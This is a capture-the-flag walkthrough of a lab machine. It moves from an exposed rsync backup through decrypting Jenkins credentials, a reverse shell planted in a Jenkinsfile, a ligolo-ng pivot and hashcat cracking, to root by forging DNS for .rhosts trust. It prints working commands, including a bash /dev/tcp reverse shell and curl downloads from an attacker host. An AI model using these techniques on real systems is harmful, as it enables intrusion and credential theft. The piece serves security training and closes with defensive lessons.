---
title: "Build"
slug: "build"
toc:
  - id: "reconnaissance"
    label: "Reconnaissance"
  - id: "anonymous-rsync-backup"
    label: "Anonymous rsync Backup"
  - id: "decrypting-jenkins-credentials"
    label: "Decrypting Jenkins Credentials"
  - id: "foothold-via-jenkins-pipeline"
    label: "Foothold via Jenkins Pipeline"
  - id: "user-flag"
    label: "User Flag"
  - id: "pivoting-into-the-internal-network"
    label: "Pivoting into the Internal Network"
  - id: "looting-the-powerdns-admin-database"
    label: "Looting the PowerDNS-Admin Database"
  - id: "privilege-escalation"
    label: "Privilege Escalation"
  - id: "root-flag"
    label: "Root Flag"
  - id: "key-takeaways"
    label: "Key Takeaways"
---

## Reconnaissance

I started with a full port scan and service detection.

```
$ nmap -p- -sCV --min-rate=3000 --max-retries=3 -Pn 10.129.234.169
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-08 21:23 +0000
Warning: 10.129.234.169 giving up on port because retransmission cap hit (3).
Nmap scan report for 10.129.234.169
Host is up (0.019s latency).
Not shown: 59916 closed tcp ports (reset), 5612 filtered tcp ports (no-response)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 47:21:73:e2:6b:96:cd:f9:13:11:af:40:c8:4d:d6:7f (ECDSA)
|_  256 2b:5e:ba:f3:72:d3:b3:09:df:25:41:29:09:f4:7b:f5 (ED25519)
53/tcp   open  domain  PowerDNS
| dns-nsid:
|   NSID: pdns (70646e73)
|_  id.server: pdns
512/tcp  open  exec    netkit-rsh rexecd
513/tcp  open  login?
514/tcp  open  shell   Netkit rshd
873/tcp  open  rsync   (protocol version 31)
3000/tcp open  http    Golang net/http server
|_http-title: Gitea: Git with a cup of tea
<SNIP>
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 82.22 seconds
```

> **Note:** This host runs a lot of legacy services, including the r-commands (512-514), rsync, PowerDNS, and Gitea on 3000.

## Anonymous rsync Backup

The rsync daemon exposed a `backups` module without authentication, holding a Jenkins archive.

```
$ rsync rsync://10.129.234.169
backups        	backups

$ rsync rsync://10.129.234.169/backups
drwxr-xr-x          4,096 2024/05/02 13:26:31 .
-rw-r--r--    376,289,280 2024/05/02 13:26:19 jenkins.tar.gz
```

I downloaded the archive.

```
$ rsync -avz rsync://10.129.234.169:/backups/jenkins.tar.gz ./
receiving incremental file list
jenkins.tar.gz

sent 47 bytes  received 303,757,653 bytes  646,981.26 bytes/sec
total size is 376,289,280  speedup is 1.24
```

Then extracted it.

```
$ tar -xf jenkins.tar.gz
```

The archive unpacked to a complete Jenkins home directory.

```
$ ls jenkins_configuration/
caches
com.cloudbees.hudson.plugins.folder.config.AbstractFolderConfiguration.xml
config.xml
copy_reference_file.log
fingerprints
hudson.model.UpdateCenter.xml
hudson.plugins.build_timeout.global.GlobalTimeOutConfiguration.xml
hudson.plugins.build_timeout.operations.BuildStepOperation.xml
hudson.plugins.git.GitSCM.xml
hudson.plugins.git.GitTool.xml
hudson.plugins.timestamper.TimestamperConfig.xml
hudson.tasks.Mailer.xml
hudson.tasks.Shell.xml
hudson.triggers.SCMTrigger.xml
identity.key.enc
io.jenkins.plugins.junit.storage.JunitTestResultStorageConfiguration.xml
jenkins.fingerprints.GlobalFingerprintConfiguration.xml
jenkins.install.InstallUtil.lastExecVersion
jenkins.install.UpgradeWizard.state
jenkins.model.ArtifactManagerConfiguration.xml
jenkins.model.GlobalBuildDiscarderConfiguration.xml
jenkins.model.JenkinsLocationConfiguration.xml
jenkins.security.ResourceDomainConfiguration.xml
jenkins.tasks.filters.EnvVarsFilterGlobalConfiguration.xml
jenkins.telemetry.Correlator.xml
jobs
logs
nodeMonitors.xml
nodes
org.jenkinsci.plugin.gitea.servers.GiteaServers.xml
org.jenkinsci.plugins.displayurlapi.DefaultDisplayURLProviderGlobalConfiguration.xml
org.jenkinsci.plugins.workflow.flow.FlowExecutionList.xml
org.jenkinsci.plugins.workflow.flow.GlobalDefaultFlowDurabilityLevel.xml
org.jenkinsci.plugins.workflow.libs.GlobalLibraries.xml
plugins
queue.xml.bak
secret.key
secret.key.not-so-secret
secrets
updates
userContent
users
war
workspace
```

## Decrypting Jenkins Credentials

I collected all the `config.xml` files, where Jenkins keeps stored credentials.

```
$ find jenkins_configuration/ -name "config.xml" > configs.txt
```

> **Note:** Jenkins encrypts stored credentials with `secrets/master.key` and `secrets/hudson.util.Secret`. Both are in the backup, so [go-decrypt-jenkins](https://github.com/thesubtlety/go-decrypt-jenkins) can recover the plaintext from each config.

I decrypted the credentials across all the config files, which gave me `buildadm:Git1234!` and an admin bcrypt hash.

```
$ for config in $(cat configs.txt); do ./go-decrypt-jenkins-linux-amd64 -m jenkins_configuration/secrets/master.key -s jenkins_configuration/secrets/hudson.util.Secret -c $config; done
username: buildadm
password: Git1234!
usernameSecret: false
id: e4048737-7acd-46fd-86ef-a3db45683d4f

id: admin
name: admin
passwordHash: #jbcrypt:$2a$10$PaXdGyit8MLC9CEPjgw15.6x0GOIZNAk2gYUTdaOB6NN/9CPcvYrG
```

## Foothold via Jenkins Pipeline

The password didn't work over SSH.

```
$ sshpass -p 'Git1234!' ssh buildadm@10.129.234.169
Permission denied, please try again.
```

The same creds worked on Gitea, where buildadm owned a `dev` repo holding a Jenkinsfile.

[![The buildadm/dev repository in Gitea with a Jenkinsfile](/images/walkthroughs/build/gitea-dev-repo.png)](/images/walkthroughs/build/gitea-dev-repo.png)

I cloned it locally.

```
$ git clone http://10.129.234.169:3000/buildadm/dev
Cloning into 'dev'...
remote: Enumerating objects: 3, done.
remote: Counting objects: 100% (3/3), done.
remote: Compressing objects: 100% (2/2), done.
remote: Total 3 (delta 0), reused 0 (delta 0), pack-reused 0
Receiving objects: 100% (3/3), done.
```

> **Note:** Pushing to this repo triggers the Jenkins pipeline, and the `sh` step runs on the Jenkins executor. Swapping it for a reverse shell gives me code execution as whatever account Jenkins builds as.

I edited the pipeline step to call back to my listener.

```
pipeline {
    agent any

    stages {
        stage('Do nothing') {
            steps {
                sh '/bin/bash -c "bash -i >& /dev/tcp/10.10.14.56/9001 0>&1"'
            }
        }
    }
}
```

I committed the edited Jenkinsfile.

```
$ git add -A
$ git commit -m 'reverse shell'
[main f3d242a] reverse shell
 Committer: Pwndalf <pwndalf@kali>
Your name and email address were configured automatically based
on your username and hostname. Please check that they are accurate.
You can suppress this message by setting them explicitly. Run the
following command and follow the instructions in your editor to edit
your configuration file:

    git config --global --edit

After doing this, you may fix the identity used for this commit with:

    git commit --amend --reset-author

 1 file changed, 2 insertions(+), 2 deletions(-)
```

I started a netcat listener on 9001.

```
$ nc -lvnp 9001
listening on [any] 9001 ...
```

Then pushed, which triggered the Jenkins build.

```
$ git push
Username for 'http://10.129.234.169:3000': buildadm
Password for 'http://buildadm@10.129.234.169:3000':
Enumerating objects: 5, done.
Counting objects: 100% (5/5), done.
Delta compression using up to 8 threads
Compressing objects: 100% (2/2), done.
Writing objects: 100% (3/3), 358 bytes | 358.00 KiB/s, done.
Total 3 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
remote: . Processing 1 references
remote: Processed 1 references in total
To http://10.129.234.169:3000/buildadm/dev
   fc9df07..980ed1d  main -> main
```

The pipeline ran my payload and connected back as root inside the Jenkins build container.

```
connect to [10.10.14.56] from (UNKNOWN) [10.129.234.169] 39886
bash: cannot set terminal process group (7): Inappropriate ioctl for device
bash: no job control in this shell
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# id
id
uid=0(root) gid=0(root) groups=0(root)
```

I upgraded to a stable shell.

```
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# SHELL=/bin/bash script -q /dev/null
<build_dev_main# SHELL=/bin/bash script -q /dev/null
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# ^Z
[1]+  Stopped                    nc -lnvp 9001
$ stty raw -echo;fg
nc -lnvp 9001
<ins_home/workspace/build_dev_main# export TERM=xterm
```

## User Flag

root's home directory in the container held the user flag.

```
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# ls -la /root/
total 20
drwxr-xr-x 3 root root 4096 May  2  2024 .
drwxr-xr-x 1 root root 4096 May  9  2024 ..
lrwxrwxrwx 1 root root    9 May  1  2024 .bash_history -> /dev/null
-r-------- 1 root root   35 May  1  2024 .rhosts
drwxr-xr-x 2 root root 4096 May  1  2024 .ssh
-rw------- 1 root root   33 Apr 15  2025 user.txt
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# cat /root/user.txt
4660************************40f7
```

## Pivoting into the Internal Network

The `.rhosts` in root's home trusted two hostnames for rlogin/rsh.

```
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# cat /root/.rhosts
admin.build.vl +
intern.build.vl +
```

[![Search explaining the .rhosts file and r-commands](/images/walkthroughs/build/rhosts-reference.png)](/images/walkthroughs/build/rhosts-reference.png)

> **Note:** The r-commands grant passwordless login based purely on the source host. rshd resolves each name in `.rhosts` and compares it to the connecting IP, so if I can make one of those two trusted names resolve to my own address I can rlogin as root.

None of the usual network utilities were installed.

```
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# netstat -ntlp
bash: netstat: command not found
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# ss -ntlp
bash: ss: command not found
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# route
bash: route: command not found
```

Its hosts file showed it sat on the 172.18.0.0/24 Docker network.

```
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main@2# cat /etc/hosts
127.0.0.1	localhost
::1	localhost ip6-localhost ip6-loopback
fe00::0	ip6-localnet
ff00::0	ip6-mcastprefix
ff02::1	ip6-allnodes
ff02::2	ip6-allrouters
172.18.0.3	5ac6c7d6fb8e
```

I uploaded a static nmap binary.

```
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main@2# curl http://10.10.14.56:8000/nmap-x64.tar.gz -O -s
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main@2# tar -xf nmap-x64.tar.gz
```

Scanning the subnet revealed the other containers.

```
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main@2# ./nmap 172.18.0.0/24 -p-
Starting Nmap 7.91 ( https://nmap.org ) at 2026-11-09 11:46 UTC
Nmap scan report for 172.18.0.1
Host is up (0.000021s latency).
Not shown: 65526 closed ports
PORT     STATE SERVICE
22/tcp   open  ssh
53/tcp   open  domain
512/tcp  open  exec
513/tcp  open  login
514/tcp  open  shell
873/tcp  open  rsync
3000/tcp open  ppp
3306/tcp open  mysql
8081/tcp open  blackice-icecap
MAC Address: 02:42:08:E8:B3:00 (Unknown)

Nmap scan report for gitea.custom (172.18.0.2)
Host is up (0.000027s latency).
Not shown: 65533 closed ports
PORT     STATE SERVICE
22/tcp   open  ssh
3000/tcp open  ppp
MAC Address: 02:42:AC:12:00:02 (Unknown)

Nmap scan report for 5ac6c7d6fb8e (172.18.0.3)
Host is up (0.000014s latency).
Not shown: 65533 closed ports
PORT      STATE SERVICE
8080/tcp  open  http-proxy
50000/tcp open  ibm-db2

Nmap scan report for pdns-db-1.custom (172.18.0.4)
Host is up (0.000027s latency).
Not shown: 65534 closed ports
PORT     STATE SERVICE
3306/tcp open  mysql
MAC Address: 02:42:AC:12:00:04 (Unknown)

Nmap scan report for pdns-pdns-1.custom (172.18.0.5)
Host is up (0.000035s latency).
Not shown: 65533 closed ports
PORT     STATE SERVICE
53/tcp   open  domain
8081/tcp open  blackice-icecap
MAC Address: 02:42:AC:12:00:05 (Unknown)

Nmap scan report for powerdns_admin.custom (172.18.0.6)
Host is up (0.000031s latency).
Not shown: 65534 closed ports
PORT   STATE SERVICE
80/tcp open  http
MAC Address: 02:42:AC:12:00:06 (Unknown)

Nmap done: 256 IP addresses (6 hosts up) scanned in 19.08 seconds
```

To reach those hosts, I prepared the ligolo-ng agent.

```
$ cp /usr/share/ligolo-ng-common-binaries/ligolo-ng_agent_0.9.2_linux_amd64 . && python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

Downloaded it onto the container.

```
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# curl http://10.10.14.56:8000/ligolo-ng_agent_0.9.2_linux_amd64 -O -s
```

And made it executable.

```
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# chmod +x ./ligolo-ng_agent_0.9.2_linux_amd64
```

I started ligolo-proxy, created the interface, and added a route for the Docker subnet.

```
$ sudo ligolo-proxy -selfcert
<SNIP>
ligolo-ng » interface_create --name ligolo
INFO[0506] Creating a new ligolo interface...
INFO[0506] Interface created!
ligolo-ng » route_add --route 172.18.0.0/24 --name ligolo
INFO[0656] Route created.
```

Then ran the agent on the container to join the tunnel.

```
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main@2# ./ligolo-ng_agent_0.9.2_linux_amd64 -connect 10.10.14.56:11601 -ignore-cert &
[1] 27933
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main@2# WARN[0000] warning, certificate validation disabled   
INFO[0000] Connection established                        addr="10.10.14.56:11601"
```

And started the tunnel.

```
ligolo-ng » INFO[0013] Agent joined.                                 id=0242ac120003 name=root@5ac6c7d6fb8e remote="10.129.234.169:35472"
ligolo-ng » session
? Specify a session : 1 - root@5ac6c7d6fb8e - 10.129.234.169:35472 - 0242ac120003
[Agent : root@5ac6c7d6fb8e] » tunnel_start
INFO[0712] Starting tunnel to root@5ac6c7d6fb8e (0242ac120003)
```

## Looting the PowerDNS-Admin Database

Through the tunnel I logged into the database container as root with no password.

```
$ mysql -h 172.18.0.4 -u root --skip-ssl-verify-server-cert
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 192
Server version: 11.3.2-MariaDB-1:11.3.2+maria~ubu2204 mariadb.org binary distribution

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| powerdnsadmin      |
| sys                |
+--------------------+
5 rows in set (0.256 sec)
```

The `powerdnsadmin` database stores the DNS web app's data.

```
MariaDB [(none)]> use powerdnsadmin;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MariaDB [powerdnsadmin]> show tables;
+-------------------------+
| Tables_in_powerdnsadmin |
+-------------------------+
| account                 |
| account_user            |
| alembic_version         |
| apikey                  |
| apikey_account          |
| comments                |
| cryptokeys              |
| domain                  |
| domain_apikey           |
| domain_setting          |
| domain_template         |
| domain_template_record  |
| domain_user             |
| domainmetadata          |
| domains                 |
| history                 |
| records                 |
| role                    |
| sessions                |
| setting                 |
| supermasters            |
| tsigkeys                |
| user                    |
+-------------------------+
23 rows in set (0.018 sec)
```

The `user` table contained the admin account's bcrypt hash.

```
MariaDB [powerdnsadmin]> select * from user;
+----+----------+--------------------------------------------------------------+-----------+----------+----------------+------------+---------+-----------+
| id | username | password                                                     | firstname | lastname | email          | otp_secret | role_id | confirmed |
+----+----------+--------------------------------------------------------------+-----------+----------+----------------+------------+---------+-----------+
|  1 | admin    | $2b$12$s1hK0o7YNkJGfu5poWx.0u1WLqKQIgJOXWjjXz7Ze3Uw5Sc2.hsEq | admin     | admin    | admin@build.vl | NULL       |       1 |         0 |
+----+----------+--------------------------------------------------------------+-----------+----------+----------------+------------+---------+-----------+
1 row in set (0.025 sec)
```

I cracked it with hashcat and rockyou.

```
$ hashcat -m 3200 admin.hash /usr/share/wordlists/rockyou.txt
<SNIP>
$2b$12$s1hK0o7YNkJGfu5poWx.0u1WLqKQIgJOXWjjXz7Ze3Uw5Sc2.hsEq:winston
<SNIP>
```

## Privilege Escalation

PowerDNS-Admin was reachable through the tunnel at 172.18.0.6.

[![The PowerDNS-Admin login page](/images/walkthroughs/build/powerdns-admin-login.png)](/images/walkthroughs/build/powerdns-admin-login.png)

The cracked password logged me in as admin with no OTP required, and the panel managed the `build.vl` zone.

[![PowerDNS-Admin dashboard showing the build.vl zone](/images/walkthroughs/build/powerdns-admin-zones.png)](/images/walkthroughs/build/powerdns-admin-zones.png)

> **Note:** This panel controls the `build.vl` zone the target resolves against. Since `intern.build.vl` is trusted in root's `.rhosts`, repointing it at my IP lets rshd match me as the trusted host and log me in as root.

I edited the `intern` record to point at my attacker IP.

[![Editing the intern A record to the attacker IP in PowerDNS-Admin](/images/walkthroughs/build/powerdns-admin-record.png)](/images/walkthroughs/build/powerdns-admin-record.png)

## Root Flag

With my IP now resolving as `intern.build.vl`, rlogin logged me straight in as root.

```
$ sudo rlogin 10.129.234.169
<SNIP>
root@build:~# cat /root/root.txt
b7b1************************a971
```

## Key Takeaways

**Backups are credential stores.** An anonymous rsync module handed over a full Jenkins backup, and its `master.key` plus `hudson.util.Secret` let me decrypt every stored credential offline. Backups deserve the same access controls as the systems they come from, and rsync modules should never be world-readable.

**CI pipelines are remote code execution by design.** Write access to a repo that feeds a Jenkins job meant my commit ran as the build account, which was root in the container. Build executors should run as low-privilege, sandboxed accounts, and repo write access should be treated as the ability to run code.

**Don't trust the network for authentication.** The r-commands authenticated purely on a hostname that I could forge once I controlled DNS. Legacy rsh/rlogin/rexec should be disabled entirely in favour of SSH keys, and `.rhosts` trust has no place on a modern host.

**Owning DNS can own the host.** Cracking the PowerDNS-Admin password let me rewrite a record the target relied on for a trust decision. Authoritative DNS is security-sensitive infrastructure: lock down its admin interfaces, use strong unique credentials, and enforce MFA.

**Segment and isolate service accounts.** A single reused database with a passwordless root login bridged the Jenkins container to the DNS admin app. Internal services should use scoped credentials and network segmentation so one foothold doesn't unlock the rest.
